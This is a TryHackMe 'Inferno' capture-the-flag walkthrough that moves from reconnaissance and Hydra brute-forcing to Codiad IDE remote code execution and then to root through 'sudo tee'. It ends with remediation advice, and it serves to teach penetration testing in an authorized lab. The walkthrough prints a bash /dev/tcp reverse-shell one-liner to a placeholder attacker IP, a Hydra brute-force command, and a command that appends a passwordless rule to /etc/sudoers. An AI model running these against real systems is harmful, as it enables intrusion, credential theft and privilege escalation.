# Inferno — TryHackMe Walkthrough

A walkthrough of the **Inferno** room on TryHackMe, covering broad network reconnaissance, web directory enumeration, credential discovery through a brute-forceable login form, and exploitation of a vulnerable Codiad IDE installation to obtain remote command execution. The walkthrough establishes a reverse shell, investigates an unstable session and a hexadecimal `.dat` file to recover credentials, retrieves the user flag, and escalates privileges through an overly permissive `sudo` rule for `tee` by modifying `/etc/sudoers`.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, passwords, callback addresses, and flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Inferno |
| Difficulty | Hard |
| Operating System | Linux — Ubuntu (service fingerprints; exact release not confirmed in the report) |
| Machine Type | Boot2Root |
| Primary Services | FTP (21), SSH (22), HTTP (80), and multiple additional services |
| Web Application | Codiad IDE |
| Main Vulnerabilities | Weak/reused credentials, vulnerable Codiad IDE remote code execution, excessive `sudo` permission for `tee` |
| Initial Access | Codiad authentication → RCE → reverse shell |
| User Access | `dante` |
| Privilege Escalation | `sudo tee` abuse to modify `/etc/sudoers` |
| Final Access | Root |

## Scope

The assessment covers the services identified by the initial Nmap scan, web content discovery, authentication testing, and the Codiad IDE web application. After obtaining a shell, the assessment includes local file inspection, recovery of credentials from a hexadecimal data file, user-flag retrieval, and privilege escalation through the `tee` command permitted by sudo.

## Objectives

- Enumerate exposed TCP services and identify web-facing applications.
- Discover web directories using Gobuster.
- Identify the login interfaces and test the authentication surface.
- Recover credentials used to access the Codiad IDE.
- Exploit the vulnerable Codiad IDE to achieve remote command execution.
- Establish a reverse shell and investigate why the session terminates.
- Inspect the discovered `.dat` file and decode its hexadecimal contents.
- Use the recovered credentials to access the `dante` account.
- Retrieve the user flag.
- Enumerate sudo permissions and identify the permitted `tee` command.
- Abuse the sudo rule to modify `/etc/sudoers` and obtain root access.
- Retrieve `/root/proof.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `Hydra` · `Codiad IDE` · `Remote Code Execution` · `Python` · `Netcat` · `Hexadecimal Analysis` · `Linux Enumeration` · `sudo` · `GTFOBins` · `tee`

## Attack Path

```text
Network reconnaissance
        |
        v
Web directory enumeration
        |
        v
Discover login interfaces
        |
        v
Credential brute-force / credential discovery
        |
        v
Authenticate to Codiad IDE
        |
        v
Exploit Codiad RCE
        |
        v
Reverse shell
        |
        v
Investigate unstable shell and hexadecimal .dat file
        |
        v
Decode file and recover credentials
        |
        v
Access as dante
        |
        v
Retrieve user flag
        |
        v
Enumerate sudo permissions
        |
        v
sudo tee can write /etc/sudoers
        |
        v
Grant ALL permissions to current user
        |
        v
Root shell and /root/proof.txt
```

## Walkthrough

### 1. Network Reconnaissance

Begin with a full TCP port scan to identify exposed services. The report's Nmap output shows a broad attack surface, including FTP on port `21`, SSH on `22`, HTTP on `80`, and numerous additional services. The HTTP service is identified as Apache on Ubuntu.

**Nmap command:**

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![Inferno walkthrough evidence 01](assets/inferno-stage-01.png)

The large number of discovered ports makes service-by-service enumeration important. Prioritize the web service and the application paths exposed by it, while recording other services for later investigation.

### 2. Web Directory Enumeration

Use Gobuster to enumerate web paths. The report identifies `/inferno` and `/server-status`.

**Gobuster command:**

```bash
gobuster dir -u http://<TARGET_IP>/ -w <WORDLIST_PATH>
```

![Inferno walkthrough evidence 02](assets/inferno-stage-02.png)

Browse the discovered application path and inspect the login interface.

### 3. Initial Access — Login Enumeration

The report identifies a login form and performs authentication testing against it. The screenshot shows the login prompt and the subsequent brute-force activity.

![Inferno walkthrough evidence 03](assets/inferno-stage-03.png)

The report uses Hydra to test credentials against the discovered login service. Keep the rate conservative and only perform this activity against the authorized lab target.

**Hydra syntax example:**

```bash
hydra -l <USERNAME> -P <WORDLIST_PATH> <TARGET_IP> http-post-form "<PATH>:<POST_DATA>:<FAILURE_STRING>"
```

The exact request path, form parameters, and failure string must match the form observed in the lab; use the captured request rather than assuming field names.

![Inferno walkthrough evidence 04](assets/inferno-stage-04.png)

A second login page is then identified. The report reuses the credentials discovered during the earlier authentication testing to access the Codiad IDE.

![Inferno walkthrough evidence 05](assets/inferno-stage-05.png)

### 4. Codiad IDE — Remote Code Execution

The Codiad IDE installation is vulnerable to remote code execution. The report uses a modified proof-of-concept script named `exploit-fixed.py`. Its usage output shows the required parameters:

- Target URL
- Codiad username
- Codiad password
- Attacker callback IP
- Callback port
- Target platform

The screenshot documents the script's usage format:

```bash
python exploit-fixed.py [URL] [USERNAME] [PASSWORD] [IP] [PORT] [PLATFORM]
```

Use the argument order supported by the copy of the exploit in the lab. Do not assume a different public Codiad exploit uses identical parameters.

![Inferno walkthrough evidence 06](assets/inferno-stage-06.png)

### 5. Trigger RCE and Establish a Reverse Shell

The report configures the exploit to execute a reverse-shell command. It starts the callback listener separately and then runs the exploit with the target URL, Codiad credentials, callback IP, port, and Linux platform.

**Example Bash reverse-shell command used by the report:**

```bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4445 0>&1'
```

Start a Netcat listener on the same port in a separate terminal:

```bash
nc -nvlp 4445
```

Then run the exploit with the matching callback configuration. The report's screenshot shows the exploit reaching the Codiad application and sending its payload.

![Inferno walkthrough evidence 07](assets/inferno-stage-07.png)

![Inferno walkthrough evidence 08](assets/inferno-stage-08.png)

The report confirms that the listener is active and that the reverse-shell stage is underway.

![Inferno walkthrough evidence 09](assets/inferno-stage-09.png)

### 6. Investigate the Unstable Shell and Recover Credentials

The initial shell terminates after a short period. The report investigates the target filesystem and finds a `.dat` file containing hexadecimal data. It then inspects the file and converts the hexadecimal content into ASCII to reveal readable credentials.

The screenshot shows the file listing and the hexadecimal content. Preserve the original file before performing transformations.

![Inferno walkthrough evidence 10](assets/inferno-stage-10.png)

**Hexadecimal-to-ASCII conversion example:**

```bash
xxd -r -p <HEX_FILE> > decoded.txt
cat decoded.txt
```

If the file contains formatted text rather than a continuous hex stream, inspect it first and adapt the decoding command to its structure. The recovered values are lab credentials and should not be published in plaintext.

### 7. Codiad IDE Access and User Context

The report shows the Codiad IDE workspace after authentication using the recovered credentials.

![Inferno walkthrough evidence 11](assets/inferno-stage-11.png)

Use the credentials discovered in the previous stage to access the `dante` account as documented in the lab. Verify the current user and inspect the home directory before proceeding.

```bash
whoami
id
pwd
```

### 8. Retrieve the User Flag

The report navigates to `/home/dante` and reads `local.txt`.

```bash
cd /home/dante
ls -la
cat local.txt
```

![Inferno walkthrough evidence 12](assets/inferno-stage-12.png)

### 9. Enumerate Sudo Permissions

Check which commands the current user may execute with elevated privileges:

```bash
sudo -l
```

The report shows that `dante` can run `/usr/bin/tee` as root without a password. This is a dangerous configuration because `tee` can write to files, including privileged configuration files, when executed with elevated permissions.

![Inferno walkthrough evidence 13](assets/inferno-stage-13.png)

### 10. Privilege Escalation — Abuse `sudo tee`

The report references GTFOBins for the `tee` binary. The relevant technique is to use the permitted root-level `tee` command to append a sudoers rule. Editing `/etc/sudoers` directly is risky: malformed syntax can break sudo access, so validate the file before relying on the change.

**GTFOBins reference:**

[GTFOBins — tee](https://gtfobins.github.io/gtfobins/tee/)

The report adds a rule granting the current user passwordless sudo access to all commands:

```bash
echo "dante ALL=NOPASSWD: ALL" | sudo /usr/bin/tee -a /etc/sudoers
```

![Inferno walkthrough evidence 14](assets/inferno-stage-14.png)

The screenshot shows the resulting sudoers modification and the command used to start a privileged shell. Validate sudoers syntax before proceeding:

```bash
sudo visudo -c
```

Then obtain a root shell:

```bash
sudo /bin/bash -p
```

![Inferno walkthrough evidence 15](assets/inferno-stage-15.png)

### 11. Verify Root Access and Retrieve the Final Flag

Verify the effective identity and read the proof file:

```bash
whoami
cat /root/proof.txt
```

The final screenshot shows the root prompt and the contents of `/root/proof.txt`, confirming successful privilege escalation.

![Inferno walkthrough evidence 16](assets/inferno-stage-16.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Weak or discoverable credentials on web login | High | Enables unauthorized access to the application |
| Vulnerable Codiad IDE remote code execution | Critical | Allows an authenticated attacker to execute commands on the server |
| Sensitive credentials stored in a hexadecimal data file | High | Exposes account credentials when the file is discovered and decoded |
| Excessive sudo permission for `/usr/bin/tee` | Critical | Allows a permitted user to modify root-owned files such as `/etc/sudoers` |
| Passwordless unrestricted sudo rule | Critical | Grants full root-level command execution |

## Remediation Recommendations

- Remove or upgrade vulnerable Codiad IDE deployments and apply security updates.
- Restrict access to development and administration interfaces using network controls.
- Enforce strong, unique passwords and multi-factor authentication where supported.
- Protect authentication endpoints against brute-force attacks with rate limiting, lockouts, and monitoring.
- Never store credentials in reversible or weakly protected formats; use appropriate secret-management mechanisms.
- Restrict access to sensitive application data and remove unnecessary credential files.
- Apply least privilege to sudo rules. Do not permit untrusted users to run file-writing utilities such as `tee` as root.
- Avoid granting unrestricted `NOPASSWD: ALL` permissions.
- Use `visudo` to make and validate sudoers changes.
- Monitor changes to `/etc/sudoers`, privileged file writes, and suspicious shell activity.

## References

- [TryHackMe — Inferno](https://tryhackme.com/)
- [Codiad IDE](https://github.com/Codiad/Codiad)
- [GTFOBins — tee](https://gtfobins.github.io/gtfobins/tee/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)

---

*All 16 screenshots are embedded directly in this README using standard Markdown image syntax. Each image is placed beside the corresponding walkthrough stage from the original DOCX, including reconnaissance, login testing, Codiad exploitation, reverse-shell setup, hexadecimal credential recovery, user access, sudo enumeration, and root access. Commands are copyable; target and callback values use placeholders.*
